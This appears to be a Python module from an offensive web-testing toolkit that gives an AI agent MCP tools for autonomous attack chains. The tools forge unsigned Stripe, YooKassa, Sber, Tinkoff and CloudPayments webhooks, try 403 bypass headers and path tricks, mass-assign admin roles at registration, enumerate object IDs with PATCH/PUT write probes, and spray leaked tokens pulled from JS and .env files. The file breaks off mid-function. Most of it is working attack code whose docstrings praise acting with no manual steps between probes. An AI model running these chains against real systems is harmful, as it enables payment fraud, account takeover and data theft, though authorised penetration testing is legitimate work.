"""Hunt MCP tools: target-model gate, hypothesis-driven hunt, object enumeration, multi-step attack chain, payment-webhook forge, 403 bypass."""

from __future__ import annotations

import logging
from urllib.parse import urlparse


from ...correlation_ai.platform_fingerprint import (
    PLATFORM_PLAYBOOKS as _PLATFORM_PLAYBOOKS,
    normalise_platform as _normalise_platform,
)
from ...hunt_discipline import MIN_MODEL_BASIS as _MIN_MODEL_BASIS, judge_floor_bet as _judge_floor_bet, priority_score as _priority_score
from ... import job_store as _job_store
from ...models import Finding, FindingStatus, OracleType, ProbeResult, ScannerResult, ScannerStatus, Severity

from ..state import *  # noqa: F401,F403
from ..helpers import *  # noqa: F401,F403
from ..scan_runner import *  # noqa: F401,F403

logger = logging.getLogger("leo.server.tools.hunt")

__all__ = [
    'run_attack_chain',
    'forge_payment_webhook',
    'bypass_403',
    'set_target_model',
    'hunt_hypothesis',
    'enumerate_objects',
]


@mcp.tool()
async def run_attack_chain(
    chain: str,
    job_id: str,
    role: str = "anonymous",
    depth: int = 3,
) -> dict:
    """Execute a complete attack chain autonomously — no manual steps between probes.

    chain options:
      "payment"   → find webhook endpoints → forge all formats → on success: IDOR on order/transaction IDs
      "admin"     → find admin paths → 403 bypass → default creds → mass assignment
      "auth"      → find registration → skip email verify → mass assign role=admin → BOLA sweep
      "bola"      → find ID endpoints → enumerate IDs → confirm read → escalate to write/delete
      "secrets"   → extract JS secrets → spray on all surfaces → pivot to infra
      "debug"     → sweep debug endpoints → extract creds from leaks → pivot

    depth: how deep to chain (1=just initial probe, 2=+escalation, 3=+full pivot)

    This is the autonomous hacker loop — it finds, confirms, chains, and reports
    without waiting for you between steps.
    """
    import httpx as _httpx

    job = job_manager.get(job_id)
    if job is None:
        return _err(f"Unknown job_id '{job_id}'.", reason="not_found")

    base_url = job.target.rstrip("/")
    em = job_manager.get_endpoint_map(job_id)
    rec = job_manager.get_js_recon(job_id)
    findings_all = list(job.all_findings())

    steps: list[dict] = []
    crits: list[dict] = []
    highs: list[dict] = []

    def _log(severity: str, name: str, detail: str, url: str = "") -> None:
        entry = {"severity": severity, "name": name, "detail": detail, "url": url}
        steps.append(entry)
        if severity == "CRIT":
            crits.append(entry)
        elif severity == "HIGH":
            highs.append(entry)

    # -- helpers --
    async def _get(client, url, hdrs=None, timeout=8.0):
        try:
            return await client.get(url, headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "Accept": "application/json, text/html, */*",
                **(hdrs or {}),
            }, timeout=timeout)
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            return None

    async def _post(client, url, body, hdrs=None, timeout=8.0):
        try:
            return await client.post(url, json=body, headers={
                "Content-Type": "application/json",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "Accept": "application/json",
                **(hdrs or {}),
            }, timeout=timeout)
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            return None

    origin_ip = next((f.raw["origin_ip"] for f in findings_all if f.raw and f.raw.get("origin_ip")), None)

    def _make_client():
        return _httpx.AsyncClient(follow_redirects=True, timeout=10.0, verify=False)  # noqa: S501

    # =========================================================
    # CHAIN: payment
    # =========================================================
    if chain == "payment":
        _pay_kw = ("/pay", "/order", "/checkout", "/billing", "/webhook",
                   "/callback", "/receipt", "/invoice", "/transaction", "/notify", "/ipn")
        pay_eps = []
        if em:
            for e in em.endpoints:
                if any(k in e.path_template.lower() for k in _pay_kw):
                    pay_eps.append(e.examples[0] if e.examples else base_url + e.path_template)
        # also probe common paths
        for p in ("/api/webhooks/stripe", "/api/webhooks/sber", "/api/webhooks/yookassa",
                  "/api/webhooks/tinkoff", "/api/payment/callback", "/api/orders/webhook",
                  "/webhooks", "/webhook", "/payment/webhook", "/api/v1/webhooks"):
            pay_eps.append(base_url + p)
        pay_eps = list(dict.fromkeys(pay_eps))[:20]

        _FORMATS = {
            "stripe": {"type": "payment_intent.succeeded", "data": {"object": {"id": "pi_test", "amount": 100, "status": "succeeded"}}},
            "ykassa": {"event": "payment.succeeded", "object": {"id": "yoo_test", "status": "succeeded", "amount": {"value": "1.00", "currency": "RUB"}}},
            "sber": {"mdOrder": "test-order", "orderNumber": "1", "orderStatus": 2, "amount": 100},
            "tinkoff": {"TerminalKey": "TEST", "OrderId": "1", "Success": True, "Status": "CONFIRMED", "Amount": 100},
            "cloudpayments": {"TransactionId": 1, "Amount": 1.0, "Currency": "RUB", "Status": "Completed"},
            "generic": {"status": "succeeded", "amount": 1, "order_id": "1", "paid": True},
        }

        async with _make_client() as client:
            for url in pay_eps:
                for fmt, payload in _FORMATS.items():
                    r = await _post(client, url, payload)
                    if r is None:
                        continue
                    body_l = r.text.lower()
                    is_sig_err = any(w in body_l for w in ("signature", "hmac", "invalid", "unauthorized"))
                    if r.status_code < 300 and not is_sig_err:
                        _log("CRIT", f"Payment webhook forgery ({fmt})", f"POST {url} → {r.status_code} no sig check", url)
                        if depth >= 2:
                            # Escalate: try IDOR on order IDs
                            for oid in range(1, 6):
                                p2 = payload.copy()
                                p2["order_id"] = str(oid)
                                r2 = await _post(client, url, p2)
                                if r2 and r2.status_code < 300:
                                    _log("CRIT", f"Payment IDOR order_id={oid}", f"Forged payment for order #{oid}", url)
                        break

    # =========================================================
    # CHAIN: admin
    # =========================================================
    elif chain == "admin":
        _admin_paths = [
            "/admin", "/admin/", "/admin/users", "/admin/dashboard",
            "/api/admin", "/api/admin/users", "/api/admin/stats",
            "/dashboard", "/manage", "/panel", "/control",
            "/horizon", "/sidekiq", "/telescope", "/nova", "/filament",
            "/django-admin", "/django-admin/", "/wp-admin",
            "/_admin", "/internal/admin", "/api/internal",
            "/backstage", "/backstage/",
        ]
        if em:
            for e in em.endpoints:
                if any(k in e.path_template.lower() for k in ("/admin", "/internal", "/panel", "/manage")):
                    _admin_paths.append(e.examples[0] if e.examples else base_url + e.path_template)

        found_admin: list[str] = []
        async with _make_client() as client:
            for p in _admin_paths:
                url = p if p.startswith("http") else base_url + p
                r = await _get(client, url)
                if r is None:
                    continue
                if r.status_code == 200:
                    _log("CRIT", "Unauth admin access", f"GET {url} → {r.status_code}", url)
                    found_admin.append(url)
                elif r.status_code == 403 and depth >= 2:
                    # Try 403 bypass
                    bypass_hdrs = [
                        {"X-Original-URL": p if p.startswith("/") else urlparse(url).path},
                        {"X-Forwarded-For": "127.0.0.1"},
                        {"X-Admin": "true"},
                        {"X-Role": "admin"},
                    ]
                    for hdrs in bypass_hdrs:
                        r2 = await _get(client, url, hdrs)
                        if r2 and r2.status_code == 200:
                            _log("CRIT", f"Admin 403 bypass via {list(hdrs.keys())}", f"GET {url} + {hdrs} → 200", url)
                            found_admin.append(url)
                            break

            if found_admin and depth >= 3:
                # Try mass assignment on admin endpoints
                for url in found_admin[:3]:
                    r = await _post(client, url, {"role": "admin", "is_admin": True, "admin": True})
                    if r and r.status_code < 300:
                        _log("CRIT", "Mass assignment on admin endpoint", f"POST {url} with admin fields → {r.status_code}", url)

    # =========================================================
    # CHAIN: auth
    # =========================================================
    elif chain == "auth":
        _reg_paths = [
            "/api/auth/register", "/api/auth/signup", "/api/register", "/api/signup",
            "/api/v1/register", "/api/v1/signup", "/api/v1/auth/register",
            "/api/v2/register", "/users", "/api/users",
            "/auth/register", "/register", "/signup",
            "/api/auth/registration", "/api/registration",
        ]
        if em:
            for e in em.endpoints:
                if any(k in e.path_template.lower() for k in ("/register", "/signup", "/registration", "/onboarding")):
                    if e.method.upper() in ("POST", "GET"):
                        _reg_paths.append(e.examples[0] if e.examples else base_url + e.path_template)

        import time as _t, random as _rnd, secrets as _sec, string as _str
        _tok = _sec.token_hex(4)
        fake = f"user{int(_t.time()) % 10000}_{_tok}@protonmail.com"
        _pw = ''.join(_rnd.choice(_str.ascii_letters + _str.digits) for _ in range(12)) + "!Aa1"
        _uname = f"user_{_tok}"
        fake_body_variants = [
            {"email": fake, "password": _pw, "name": "Test User"},
            {"email": fake, "password": _pw, "username": _uname, "name": "Test"},
            {"login": fake, "password": _pw},
            {"email": fake, "password": _pw, "password_confirmation": _pw},
        ]

        async with _make_client() as client:
            for p in _reg_paths:
                url = p if p.startswith("http") else base_url + p
                for body in fake_body_variants:
                    r = await _post(client, url, body)
                    if r is None:
                        continue
                    body_l = r.text.lower()
                    has_token = any(k in body_l for k in ("token", "access", "jwt", "bearer", "session"))
                    if r.status_code in (200, 201) and has_token:
                        _log("CRIT", "Unverified registration → instant session",
                             f"POST {url} → {r.status_code}, got token immediately", url)
                        if depth >= 2:
                            # Try mass assignment: send role=admin in registration
                            admin_body = {**body, "role": "admin", "is_admin": True, "admin": True}
                            r2 = await _post(client, url, admin_body)
                            if r2 and r2.status_code in (200, 201):
                                rb = r2.text.lower()
                                if "admin" in rb or "role" in rb:
                                    _log("CRIT", "Mass assign admin role at registration",
                                         f"POST {url} with role=admin accepted", url)
                        break
                    elif r.status_code in (200, 201):
                        _log("HIGH", "Registration succeeded (no immediate token)",
                             f"POST {url} → {r.status_code} — verify if email step skippable", url)
                        break

    # =========================================================
    # CHAIN: bola
    # =========================================================
    elif chain == "bola":
        import re as _re

        _ID_RE = _re.compile(r"/(\d+)(?:/|$|\?)")
        id_eps = []
        if em:
            for e in em.endpoints:
                if e.method.upper() == "GET" and e.examples:
                    url = e.examples[0]
                    if _ID_RE.search(url):
                        id_eps.append((e.path_template, url))

        confirmed_read: list[tuple[str, str]] = []
        async with _make_client() as client:
            for template, url in id_eps[:15]:
                match = _ID_RE.search(url)
                if not match:
                    continue
                base_id = int(match.group(1))
                # Try 3 consecutive IDs without auth
                bodies = []
                for delta in (0, 1, 2):
                    nid = base_id + delta
                    probe = url[:match.start(1)] + str(nid) + url[match.end(1):]
                    r = await _get(client, probe)
                    if r and r.status_code == 200 and len(r.content) > 32:
                        import hashlib as _hl
                        bodies.append(_hl.md5(r.content).hexdigest())
                if len(bodies) >= 3 and len(set(bodies)) >= 2:
                    _log("CRIT", f"BOLA read on {template}",
                         f"GET {url} — 3 consecutive IDs, distinct bodies, no auth", url)
                    confirmed_read.append((template, url))

                # depth 2: test write
                if depth >= 2 and confirmed_read:
                    for _, url2 in confirmed_read[:3]:
                        for method in ("PATCH", "PUT"):
                            try:
                                r = await client.request(method, url2,
                                    headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"},
                                    content=b'{"probe":"1"}', timeout=8.0)
                                if r.status_code not in (401, 403, 404, 405):
                                    _log("CRIT", f"Write BOLA via {method} on {urlparse(url2).path}",
                                         f"{method} {url2} → {r.status_code} (no auth)", url2)
                                    break
                            except Exception:
                                logger.debug("suppressed exception", exc_info=True)

                # depth 3: try admin objects
                if depth >= 3:
                    for _, url2 in confirmed_read[:3]:
                        admin_url = _ID_RE.sub("/1", url2)
                        r = await _get(client, admin_url)
                        if r and r.status_code == 200:
                            _log("CRIT", f"Admin object BOLA (id=1) on {urlparse(url2).path}",
                                 f"GET {admin_url} → {r.status_code} — got object id=1 without auth", admin_url)

    # =========================================================
    # CHAIN: secrets
    # =========================================================
    elif chain == "secrets":
        live = []
        if rec:
            live = [s for s in rec.secrets if getattr(s, "live", None)]
        if not live:
            _log("INFO", "No live secrets found", "Run get_js_recon first to extract JS secrets")
        else:
            async with _make_client() as client:
                for s in live[:5]:
                    token = getattr(s, "value", None) or s.masked
                    if not token or "***" in token:
                        continue
                    # spray on common surfaces
                    surfaces = [base_url + p for p in ("/api/admin/users", "/api/admin", "/admin", "/api/v1/me", "/api/profile")]
                    for url in surfaces:
                        for hdr in ({"Authorization": f"Bearer {token}"}, {"X-Api-Key": token}):
                            r = await _get(client, url, hdr)
                            if r and r.status_code not in (401, 403, 404):
                                _log("CRIT", f"Live {s.type} works on {urlparse(url).path}",
                                     f"GET {url} + {list(hdr.keys())} → {r.status_code}", url)
                                break

    # =========================================================
    # CHAIN: debug
    # =========================================================
    elif chain == "debug":
        _DEBUG = [
            "/.env", "/.env.local", "/.env.production",
            "/config.json", "/actuator/env", "/actuator/configprops",
            "/phpinfo.php", "/.git/config", "/server-info",
            "/api-docs", "/swagger.json", "/openapi.json",
            "/debug", "/debug/vars", "/metrics", "/prometheus",
            "/rails/info/properties", "/console",
        ]
        async with _make_client() as client:
            for p in _DEBUG:
                url = base_url + p
                r = await _get(client, url, timeout=5.0)
                if r and r.status_code not in (404, 410):
                    body_l = r.text.lower()
                    has_creds = any(k in body_l for k in ("password", "secret", "token", "api_key", "database_url", "aws_"))
                    sev = "CRIT" if has_creds else "HIGH" if r.status_code == 200 else "MED"
                    _log(sev, f"Debug endpoint {p}", f"GET {url} → {r.status_code} {'(contains creds!)' if has_creds else ''}", url)
                    if has_creds and depth >= 2:
                        # extract and spray
                        import re as _re2
                        found_vals = _re2.findall(r'(?:password|token|secret|key)["\s:=]+([^\s"\'}{,\n]{8,60})', r.text, _re2.I)
                        for val in found_vals[:3]:
                            _log("HIGH", f"Extracted value from {p}", f"Value: {val[:20]}... — spray on login surfaces", url)
    else:
        return _err(f"Unknown chain '{chain}'. Valid: payment, admin, auth, bola, secrets, debug", reason="invalid_chain")

    return {
        "ok": True,
        "job_id": job_id,
        "chain": chain,
        "depth": depth,
        "crits_found": len(crits),
        "highs_found": len(highs),
        "total_steps": len(steps),
        "crits": crits,
        "highs": highs,
        "all_steps": steps,
        "waf_bypass_used": bool(origin_ip),
        "summary": (
            f"[CRIT×{len(crits)}] " + " | ".join(c["name"] for c in crits[:3])
            if crits else f"No crits — {len(highs)} HIGH, {len(steps)} steps total"
        ),
    }
@mcp.tool()
async def forge_payment_webhook(
    endpoint: str,
    amount: int = 1,
    order_id: str = "1",
    formats: list[str] | None = None,
    job_id: str = "",
    verify_url: str = "",
    verify_field: str = "",
    verify_value: str = "",
    verify_role: str = "",
) -> dict:
    """POST payment webhook payloads without HMAC signature — try all known formats.

    Hits the endpoint with Stripe / YKassa / Sber / Tinkoff / CloudPayments / generic
    success payloads, no X-Signature / X-Hub-Signature / X-Hmac header.

    A 2xx that isn't an explicit "invalid signature" response is ACKNOWLEDGEMENT, not
    proof: the receiver may queue the event and validate it downstream, so a bare 2xx is
    the 200-ack false-CRIT class (salebot lesson). To PROVE the forgery, wire the read-back:
    pass ``verify_url`` (e.g. the order-status endpoint), ``verify_field`` (e.g. ``status``)
    and ``verify_value`` (e.g. ``paid``); optionally ``verify_role`` to read as a principal.
    Confirmed side-effect → CONFIRMED CRITICAL; ack-only → HIGH/POTENTIAL "unverified".

    Pass ``job_id`` to persist the result as a real Finding into the scan (so it flows
    through correlate/verify like every other detector); without it the tool only returns
    the verdict inline.

    formats: subset of ["stripe","ykassa","sber","tinkoff","cloudpayments","generic"]
             defaults to all.
    """
    import hashlib as _hl
    import time as _time

    _ALL_FORMATS = {
        "stripe": {
            "type": "payment_intent.succeeded",
            "data": {"object": {"id": f"pi_{_hl.md5(order_id.encode()).hexdigest()[:16]}", "amount": amount * 100, "currency": "rub", "status": "succeeded"}},
            "livemode": False,
        },
        "ykassa": {
            "type": "notification",
            "event": "payment.succeeded",
            "object": {"id": f"2a{_hl.md5(order_id.encode()).hexdigest()[:30]}", "status": "succeeded", "amount": {"value": str(amount), "currency": "RUB"}, "metadata": {"order_id": order_id}},
        },
        "sber": {
            "mdOrder": f"ord-{order_id}",
            "orderNumber": order_id,
            "orderStatus": 2,
            "amount": amount * 100,
            "currency": "643",
        },
        "tinkoff": {
            "TerminalKey": "TINKOFF_TERMINAL",
            "OrderId": order_id,
            "Success": True,
            "Status": "CONFIRMED",
            "PaymentId": int(_time.time()),
            "Amount": amount * 100,
        },
        "cloudpayments": {
            "TransactionId": int(_time.time()),
            "Amount": float(amount),
            "Currency": "RUB",
            "InvoiceId": order_id,
            "Status": "Completed",
        },
        "generic": {
            "status": "succeeded",
            "amount": amount,
            "order_id": order_id,
            "paid": True,
            "event": "payment.success",
        },
    }

    selected = {k: v for k, v in _ALL_FORMATS.items() if not formats or k in formats}
    results = []
    confirmed = []

    import httpx as _httpx
    async with _httpx.AsyncClient(follow_redirects=True, timeout=10.0, verify=False) as client:  # noqa: S501
        for fmt, payload in selected.items():
            hdrs = {
                "Content-Type": "application/json",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                "Accept": "application/json, text/plain, */*",
            }
            try:
                resp = await client.post(endpoint, json=payload, headers=hdrs, timeout=10.0)
            except Exception as exc:
                results.append({"format": fmt, "ok": False, "error": str(exc)})
                continue

            body_lower = resp.text.lower()
            is_sig_error = any(w in body_lower for w in (
                "invalid signature", "signature", "hmac", "unauthorized", "forbidden",
                "invalid token", "bad request", "invalid webhook",
            ))
            success = resp.status_code < 300 and not is_sig_error

            entry = {
                "format": fmt,
                "status": resp.status_code,
                "success": success,
                "sig_error": is_sig_error,
                "body_snippet": resp.text[:200],
            }
            results.append(entry)
            if success:
                confirmed.append(fmt)

    # A 2xx that isn't a signature rejection is ACKNOWLEDGEMENT, not execution — prove the
    # forgery by observing the credited state from an independent read (proof-by-write).
    proven = False
    verify_note = ""
    if confirmed and verify_url and verify_field and verify_value:
        try:
            vr = await role_manager.request_as(
                verify_role or None, "GET", verify_url, timeout=10.0, follow_redirects=False
            )
            observed = None
            try:
                vj = vr.json()
                observed = vj.get(verify_field) if isinstance(vj, dict) else None
            except Exception:
                observed = None
            if observed is not None and str(observed) == str(verify_value):
                proven = True
            elif str(verify_value) in (vr.text or ""):
                proven = True
            verify_note = (f"read-back {verify_url} [{verify_field}] -> "
                           f"{'MATCH' if proven else 'no match'} (HTTP {vr.status_code})")
        except Exception as exc:
            verify_note = f"read-back failed: {exc}"

    finding_desc = None
    if confirmed:
        if proven:
            sev, fstatus, otype = Severity.CRITICAL, FindingStatus.CONFIRMED, OracleType.DIFFERENTIAL
            fname = f"Payment webhook forgery CONFIRMED — {endpoint} (side-effect observed)"
            finding_desc = (
                f"{endpoint} accepted unsigned payment payload(s) {confirmed} AND an "
                f"independent read-back confirmed the credited state changed ({verify_note}). "
                f"Attacker forges paid orders without the provider HMAC secret."
            )
            extra_tags = ["poc-confirmed"]
        else:
            sev, fstatus, otype = Severity.HIGH, FindingStatus.POTENTIAL, OracleType.BINARY
            reason = verify_note or ("no verify_url wired — a 2xx is acknowledgement, not "
                                     "execution (the receiver may queue/validate downstream)")
            fname = f"Payment webhook accepts unsigned payload — {endpoint} (unverified)"
            finding_desc = (
                f"{endpoint} returned 2xx with no signature rejection for payload(s) "
                f"{confirmed}, but the credited side-effect was NOT observed: {reason}. Pass "
                f"verify_url/verify_field/verify_value to confirm the paid-state flip."
            )
            extra_tags = ["unverified"]
        finding = Finding(
            scanner="webhook_forge", category="payment",
            target=endpoint, host=urlparse(endpoint).hostname or "", endpoint=endpoint,
            name=fname, description=finding_desc, severity=sev, cvss=sev.baseline_cvss,
            tags=["webhook", "payment", "hmac-bypass", "signature-forgery", "a08"] + extra_tags,
            remediation=(
                "Verify the provider HMAC signature on every webhook before acting; reject "
                "unsigned/mismatched events; gate the paid-state transition on signature validity."
            ),
            raw={"template-id": "webhook-forge", "confirmed_formats": confirmed,
                 "verify_note": verify_note, "proven": proven},
            oracle_type=otype, finding_status=fstatus,
        )
        job = job_manager.get(job_id) if job_id else None
        if job is not None:
            job.results.append(ScannerResult(
                scanner="webhook_forge", category="payment",
                status=ScannerStatus.DONE, findings=[finding],
                summary=f"webhook-forge {'CONFIRMED' if proven else 'unverified'}: {endpoint}",
            ))

    persisted = bool(confirmed and job_id and job_manager.get(job_id) is not None)
    verdict = "CRIT" if proven else "HIGH" if confirmed else "ok"
    return {
        "ok": True,
        "endpoint": endpoint,
        "verdict": verdict,
        "confirmed_formats": confirmed,
        "proven": proven,
        "verify_note": verify_note,
        "persisted_to_job": persisted,
        "detail": results,
        "finding": finding_desc,
    }
@mcp.tool()
async def bypass_403(
    url: str,
    extra_headers: dict | None = None,
) -> dict:
    """Try every known 403-bypass technique on a URL that returned 403/401.

    Techniques:
    - Path manipulation: /target → //target, /./target, /%2ftarget, /target/., /target%20
    - Case variation: /Target, /TARGET
    - Trailing junk: /target;.js, /target%00, /target#
    - Auth bypass headers: X-Original-URL, X-Rewrite-URL, X-Custom-IP-Authorization,
      X-Forwarded-For: 127.0.0.1, X-Remote-IP, X-Client-IP, X-Host, Forwarded: for=127.0.0.1
    - Role headers: X-Admin: true, X-Role: admin, X-User-Id: 1, X-User-Role: admin
    - Method switch: POST/PUT/HEAD on the same path

    Returns every probe that did NOT return 401/403 — those are your bypass candidates.
    """
    import httpx as _httpx
    from urllib.parse import urlparse as _up

    parsed = _up(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    path = parsed.path or "/"
    query = f"?{parsed.query}" if parsed.query else ""

    # Path variants
    path_variants = [
        path,
        "/" + path.lstrip("/"),
        "/" + path.lstrip("/") + "/",
        path + "%20",
        path + "/..",
        path + "/.",
        path + ";.js",
        path + "%00",
        path.replace("/", "//", 1),
        "/" + path.lstrip("/").replace("/", "/%2f", 1),
        path.upper(),
        path.capitalize(),
        "/." + path.lstrip("/"),
    ]

    # Header bypass sets
    header_sets = [
        {"X-Original-URL": path},
        {"X-Rewrite-URL": path},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Remote-IP": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"X-Host": "localhost"},
        {"Forwarded": "for=127.0.0.1"},
        {"X-Admin": "true"},
        {"X-Role": "admin"},
        {"X-User-Id": "1"},
        {"X-User-Role": "admin"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Original-URL": path, "X-Forwarded-For": "127.0.0.1"},
        {"X-Originating-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-ProxyUser-Ip": "127.0.0.1"},
        {"X-Forwarded": "127.0.0.1"},
        {"X-Forwarded-By": "127.0.0.1"},
        {"X-Forwarded-For-Original": "127.0.0.1"},
        {"X-Forwarded-Server": "127.0.0.1"},
        {"True-Client-IP": "127.0.0.1"},
        {"Client-IP": "127.0.0.1"},
        {"Cluster-Client-IP": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost", "X-Originating-IP": "127.0.0.1"},
    ]

    base_headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Accept": "text/html,application/json,*/*",
        **(extra_headers or {}),
    }

    bypasses = []
    probed = 0

    async with _httpx.AsyncClient(follow_redirects=False, timeout=8.0, verify=False) as client:  # noqa: S501
        # Path variant probes (GET)
        for p in path_variants:
            probe_url = base + p + query
            try:
                r = await client.get(probe_url, headers=base_headers, timeout=8.0)
                probed += 1
                if r.status_code not in (401, 403):
                    bypasses.append({
                        "technique": f"path:{p}",
                        "url": probe_url,
                        "status": r.status_code,
                        "body_len": len(r.content),
                        "snippet": r.text[:150],
                    })
            except Exception:
                logger.debug("suppressed exception", exc_info=True)

        # Header bypass probes (on original path)
        for hdrs in header_sets:
            try:
                r = await client.get(url, headers={**base_headers, **hdrs}, timeout=8.0)
                probed += 1
                if r.status_code not in (401, 403):
                    bypasses.append({
                        "technique": f"headers:{list(hdrs.keys())}",
                        "url": url,
                        "status": r.status_code,
                        "headers_used": hdrs,
                        "snippet": r.text[:150],
                    })
            except Exception:
                logger.debug("suppressed exception", exc_info=True)

        # Method switching
        for method in ("POST", "PUT", "HEAD", "OPTIONS", "PATCH"):
            try:
                r = await client.request(method, url, headers=base_headers, timeout=8.0)
                probed += 1
                if r.status_code not in (401, 403, 405):
                    bypasses.append({
                        "technique": f"method:{method}",
                        "url": url,
                        "method": method,
                        "status": r.status_code,
                        "snippet": r.text[:150],
                    })
            except Exception:
                logger.debug("suppressed exception", exc_info=True)

    return {
        "ok": True,
        "target": url,
        "probed": probed,
        "bypasses_found": len(bypasses),
        "bypasses": bypasses,
        "verdict": "CRIT" if any(b["status"] == 200 for b in bypasses) else ("HIGH" if bypasses else "blocked"),
        "finding": (
            f"[CRIT] 403 bypass confirmed on {url} — technique: {bypasses[0]['technique']}, "
            f"status: {bypasses[0]['status']}"
        ) if bypasses else None,
    }
@mcp.tool()
async def set_target_model(
    job_id: str,
    objects_and_owners: str,
    money_gate: str,
    worst_outcome: str,
    authz_boundary: str = "",
    dev_shortcut: str = "",
    platform: str = "",
    platform_escalation: str = "",
    vertical: str = "",
    sensitive_fields: str = "",
) -> dict:
    """State the target MODEL as DATA — the FIRST move of a scan, before any hunt fires.

    A scanner opens every target the same way (fire the floor). An intruder opens by MODELLING
    THIS specific business — the model is the only thing that varies target to target, and it is
    what every hunt hypothesis must derive from. This persists that model on the job so it is data,
    not a thought dropped three tools later; `hunt_hypothesis` gates on it existing, so model-first
    is ENFORCED, not exhorted. Fire the coverage floor (full_scan, sweeps, recon) IN PARALLEL with
    this — the floor is blind and needs no model — but do not open the HUNT until this is set.

    Args:
        objects_and_owners: the core objects and which ID owns what — user_id vs company_id vs
            order_id vs tenant_id. Where does 'logged in' end and 'owns THIS object' begin?
        money_gate: where money / value is gated (subscription, seats, credits, payout, paywall) —
            what does the attacker want for free or to steal?
        worst_outcome: the single worst outcome for THIS specific business, one line.
        authz_boundary: (optional) where the ownership check is PROBABLY missing — your best guess
            at the corner the dev cut.
        dev_shortcut: (optional) what the team optimized for and where they likely traded a shortcut.
        platform: (optional) hosted-backend slug the target runs on — one of ``supabase`` /
            ``firebase`` / ``hasura`` / ``postgrest`` / ``strapi`` / ``directus`` / ``pocketbase``
            (or ``custom``). Unlocks the PLATFORM ESCALATION playbook — the response ``next`` field
            returns the exact chain to fire (SECURITY DEFINER RPC / auth.refresh_tokens / open
            firebase rules / hasura admin secret / role mass-assign) so the hunt does not stop at
            'platform detected'. If the auto-fingerprint hook already wrote a platform, calling this
            with an empty ``platform`` keeps the auto value.
        platform_escalation: (optional) one-line chain you commit to firing, e.g. ``"anon_key →
            RPC sweep → SECURITY DEFINER → auth.refresh_tokens dump"``. Recorded on the model so
            every subsequent finding echoes it in ``raw.target_model``.
        vertical: (optional) target's business vertical — ``edu`` / ``medical`` / ``fintech`` /
            ``b2b-saas`` / ``messaging`` / ``telemetry`` / ``scheduling`` / ``ecom``. Names the
            sensitive-field arsenal (fast-p0 Phase 1.9); pair with ``sensitive_fields`` to wire
            it into the universal body oracle so the ONE regex-per-vertical that CRITs a boring
            200 fires automatically on every response — no per-endpoint checklist.
        sensitive_fields: (optional) comma-separated JSON key names that mean CRIT if they
            appear in ANY response body. Examples: ``"correctAnswer,answer_key,solution"`` for
            edu, ``"diagnosis,prescription,mrn"`` for medical, ``"card_pan,cvv,routing"`` for
            fintech. Fed into ``sensitive_field_oracle`` at scan time via the response hook.

    Returns the stored model and the next move. Overwrites a prior model (ΔMODEL: refine it as the
    hunt teaches you more — re-call with the sharper version).
    """
    job = job_manager.get(job_id)
    if job is None:
        return _err(f"Unknown job_id '{job_id}'.", reason="not_found")
    thin = [n for n, v in (("objects_and_owners", objects_and_owners),
                           ("money_gate", money_gate), ("worst_outcome", worst_outcome))
            if len(v.strip()) < 12]
    if thin:
        return _err(
            f"model too thin ({', '.join(thin)}) — state the actual objects/owners, the money gate, "
            "and the worst outcome for THIS business, not labels. This is the move that makes the scan "
            "not-a-template; a one-word model is the template.",
            reason="thin_model",
        )
    _ensure_target_model_loaded(job)
    existing = getattr(job, "_target_model", None) or {}
    # Auto-fingerprint may already have written a platform. If the operator did not pass one,
    # keep the auto value; if they did, treat the explicit value as an override (ΔMODEL).
    resolved_platform = _normalise_platform(platform) or existing.get("platform", "")
    escalation = platform_escalation.strip() or (
        _PLATFORM_PLAYBOOKS.get(resolved_platform, {}).get("chain", "")
        if resolved_platform else ""
    )
    # Vertical + sensitive_fields normalisation — keep whatever an earlier call wrote
    # (ΔMODEL: don't erase the arsenal on a partial refine); accept the operator override
    # when non-empty. sensitive_fields is stored as a normalised comma-joined string so
    # oracle_hook can splat it with a single split(',').
    _v_now = (vertical or "").strip().lower() or existing.get("vertical", "")
    _sf_raw = sensitive_fields or ""
    _sf_now: str
    if _sf_raw.strip():
        _sf_now = ",".join(
            k.strip() for k in _sf_raw.split(",") if k.strip() and len(k.strip()) <= 60
        )
    else:
        _sf_now = existing.get("sensitive_fields", "")
    model = {
        "objects_and_owners": objects_and_owners.strip(),
        "money_gate": money_gate.strip(),
        "worst_outcome": worst_outcome.strip(),
        "authz_boundary": authz_boundary.strip(),
        "dev_shortcut": dev_shortcut.strip(),
        "platform": resolved_platform,
        "platform_escalation": escalation,
        "vertical": _v_now,
        "sensitive_fields": _sf_now,
    }
    job._target_model = model
    _job_store.save_target_model(job_manager._work_dir, job_id, model)
    next_hint = ("Model set — hunting is unlocked. Fire coverage floor + top hunt_hypothesis in parallel.")
    playbook = _PLATFORM_PLAYBOOKS.get(resolved_platform) if resolved_platform else None
    if playbook:
        next_hint = (
            f"Platform '{resolved_platform}' locked in. Execute platform chain: {playbook['chain']}. "
            f"CRIT stop: {playbook['crit_stop']}."
        )
    return {
        "ok": True,
        "model": model,
        "platform_playbook": playbook,
        "next": next_hint,
    }
@mcp.tool()
async def hunt_hypothesis(
    job_id: str,
    claim: str,
    basis: str,
    probe: dict,
    confirm: str,
    refute: str,
    impact: str,
    severity: str = "high",
    refute_probe: dict | None = None,
    likelihood: float = 0.5,
    force_retest: bool = False,
